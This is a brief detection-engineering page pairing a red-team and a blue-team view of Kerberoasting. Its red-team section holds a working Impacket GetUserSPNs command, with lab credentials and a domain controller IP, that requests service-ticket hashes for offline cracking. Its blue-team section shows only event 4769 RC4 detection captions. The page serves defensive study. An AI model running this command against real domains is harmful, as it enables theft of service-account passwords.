---
title: "Kerberoasting Investigation"
weight: 6
tactic: "Credential Access"
pair: "/detection-engineering/kerberoasting-detection/"
---

Kerberoasting is the use of a valid set of user credentials in order to request a TGS for service accounts so that you can decrypt the service account password. It is not common for a workstation / user to query service accounts in such a volume unless it is administrative in nature.

Based on this assumption, we will create the red and blue team sections as mentioned above.

## Red Team

```
Sudo getuserspns.py potam.local/khoi:P@ssword1!? -dc-ip 192.168.2.129 -request
```

![GetUserSPNs output with TGS hashes for svc_sql and svc_sql2](images/getuserspns-output.webp)

## Blue Team

![4769 service ticket requests with RC4-HMAC encryption](images/kibana-4769-rc4.webp)
